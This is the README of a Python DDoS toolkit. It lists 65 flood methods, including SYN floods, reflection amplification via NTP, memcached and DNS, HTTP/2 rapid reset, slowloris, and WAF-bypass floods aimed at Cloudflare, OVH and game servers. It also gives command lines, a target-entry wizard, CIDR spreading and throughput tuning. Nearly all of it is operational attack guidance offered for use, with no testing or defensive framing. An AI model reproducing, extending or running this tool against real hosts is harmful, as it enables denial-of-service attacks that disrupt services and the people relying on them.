# ddos suite v3.0 — penguin visual edition

Single-directory, stdlib-only L4/L7 traffic generator. No pip installs except
`h2` if you want `h2rapid`.

```
ddos.py        entry: typed-command console, CLI, dashboard loop
engine.py      packet builders, L4 sender processes, L7 asyncio engine
ui.py          truecolor renderer: banner, big digits, panels, graph, console
methods.py     the 65-method registry (metadata, descriptions, factors)
reflectors.txt amplifier list + how to verify each protocol
verify.py      offline builder verification (no network, no root)
test_render.py headless render check for dashboard + console frames
test_console.py scripted keystrokes through the typed console + a live run
test_dash.py   headless dashboard drive with a fake tty
```

## Run

```
python ddos.py                       typed-command console -> run -> dashboard
python ddos.py --list                every method
python ddos.py l4 syn --target 10.0.0.5 --port 443 -w 8
python ddos.py l4 amp:ntp --target 10.0.0.5 -w 8
python ddos.py l4 udp --target 10.0.0.5 --port 53 --size 1400 -w 8
python ddos.py l7 get --url https://target.tld/ -c 400 --pipeline 8
python ddos.py l7 h2rapid --url https://target.tld/ -c 200 --streams 500
python ddos.py l7 slow --url http://target.tld/ -c 800 --interval 8
python ddos.py l4 raknet --target 10.0.0.5 --port 19132 -w 8
python ddos.py l4 samp --target 10.0.0.5 --port 7777 -w 8
python ddos.py l4 udpcustom --target 10.0.0.5 --port 80 --payload hex:41424344
python ddos.py l4 udpbig --target 198.51.100.0/24 --size 1400 -w 8   # CIDR target spread
python ddos.py l7 browser --url https://target.tld/ -c 200 --pipeline 4
python ddos.py l7 httpsbypass --url https://target.tld/ -c 200
python ddos.py l4 udp --target 10.0.0.5 --duration 30 --plain   # pipe-friendly
```

Global flags: `--theme penguin|cyan|matrix|ember|violet`, `--plain`, `--list`.
`--theme` and `--plain` are accepted before or after the subcommand.
Default theme is `penguin` (green/white/black, matching the pystyle visual).

## Console (no args, tty)

Guided wizard — answer one question at a time, Enter accepts the [default].
Prompts use the `{?}` question / `{.} ->` input style.

```
  {?} choose what you wanna use:  l4 or l7   (amp too — or type a method name)
  {.} -> l7
  {+} great, these are the l7 methods:
    get         url [c p d]        HTTP GET flood
    ...
  {?} which l7 method?   (type help for the full list)
  {.} -> get
  {?} url   (e.g. https://target.tld/)
  {.} -> https://target.tld/
  {?} concurrency  [200]
  {.} ->
  {?} duration seconds  [0 = until q]
  {.} -> 30
```

l7 asks: method → url → concurrency [200] → interval [8] (slow/slowpost) or
streams [200] (h2rapid) → duration [0]. Amp asks: method → ip → duration [0].
`back` steps to the previous question; `reset` starts over. At any question
`l4` / `l7` / `amp` or any method name jumps straight there (typing `udp` from
anywhere selects UDP and asks for ip). `help`, `theme <name>`, `clear`, `exit`
work at every prompt.

## Banner

The art is the pystyle visual: braille word logo + braille figure, white-to-
accent diagonal gradient, centered. It picks the biggest form the window fits:

| window | art |
|---|---|
| W ≥ 118 and H ≥ 37 (console) / 40 (dashboard) | logo + figure side by side (115×24) |
| W ≥ 52 and H ≥ 37 / 40 | figure alone (50×24) |
| W ≥ 62, H ≥ 20 / 23 | word logo alone (62×7) |
| smaller | compact `D D O S   S U I T E` line |

## Dashboard keys

Single keys while a run is live: `q` stop · `p` pause/resume · `r` reset ·
`t` next theme. Ctrl+C also stops and prints the session summary.

## Method matrix (65)

**L4 raw** (Linux root): `syn` `ack` `rst` `fin` `psh` `xmas` `icmp` `frag`
**L4 protocol raw** (Linux root): `tcpboom` `ovh` `socket` `tcp-godly` `tcprdp`
`ssh` `tcpbypass` `mcje` `discord`

**L4 socket** (any OS): `tcp` `udp` `udprand` `tcp-moje` `homehold` `openvpn`
`udpcustom` `samp` `gmod` `udpbypass` `udpbig` `raknet` `game` `fivem`
`udp-gbps` `udp-pps`

Every `[CIDR]`-capable L4 method resolves a target like `198.51.100.0/24` to a
random host per packet. `udpcustom` takes `--payload` (plain text or
`hex:0011aabb`), and the wizard asks for it as an extra step. `udpbig` defaults
to 1400 bytes, `udp-gbps` to 1472 bytes; `--size` overrides either.

**Amplification** (Linux root): `ntp` `wsdiscovery` `memcached` `cldap` `ripv1`
`snmp` `portmap` `netbios` `steam` `quake3` `dns` `ssdp` `chargen` `qotd`
(canonical keys are `amp:<name>`; the console and `use` accept the short name)

**L7** (any OS): `get` `post` `head` `put` `range` `cookie` `multipart`
`random` `slow` `slowpost` `tlshand` `h2rapid` `http-cf` `http-emulate`
`http-raw` `tls` `browser` `httpsbypass`

`tlshand` is the old TLS handshake flood; `tls` is now the HTTP/2 encrypted
query flood from the panel list. `http-cf` `http-emulate` `http-raw` `tls`
`browser` `httpsbypass` send full Chrome/Firefox browser profiles with
persistent per-client cookie jars, ALPN h2 when `h2` is installed and
HTTP/1.1 keep-alive as fallback. `httpsbypass` adds WAF-facing headers
(`X-Forwarded-For`, `CF-Connecting-IP`, `True-Client-IP`, shuffled header
order). All six run without `h2`; install `h2` to get HTTP/2 streams.

## Platform truth

- Windows raw sockets block TCP data and non-local-source UDP (MS KB 884487).
  Raw L4 and every `amp:*` mode exit 2 with a clear message on Windows. Use
  Linux or WSL2 as root.
- Socket L4 (`udp`, `udprand`, `tcp`, `samp`, `gmod`, `raknet`, `game`,
  `fivem`, `openvpn`, `homehold`, `udpcustom`, `udpbypass`, `udpbig`,
  `udp-gbps`, `udp-pps`, `tcp-moje`) and every L7 mode run on Windows as a
  normal user.
- Raw L4 (`tcpboom`, `ovh`, `socket`, `tcp-godly`, `tcprdp`, `ssh`,
  `tcpbypass`, `mcje`, `discord`) exit 2 on Windows with the message above.
- `h2rapid` needs `pip install h2`; everything else is stdlib. The browser L7
  methods use `h2` when present and fall back to HTTP/1.1 otherwise.
- The renderer writes UTF-8 bytes straight to the stdout buffer and enables
  VT processing + codepage 65001 on Windows, so block glyphs render in any
  console; truecolor needs a terminal that understands 24-bit SGR.

## Tuning

- L4 pps scales with `-w` processes; `SO_SNDBUF` is already 4 MB. Python
  sendto tops out around 60–150k pps/process — compile the sender for 10Mpps+.
- L7 rate = `connections x requests-per-connection`. Raise `--pipeline` to
  amortize the handshake; `--read 0` skips response reads (pure request
  pressure), `--read 512` forces the server to serialize a response.
- `slow`/`slowpost` hold one server-side concurrency slot per socket for the
  whole run — `-c` is your slot count, not your request rate.
- Amplification factor is decided by `reflectors.txt`, not by the engine.
  Verify every line before it goes in.
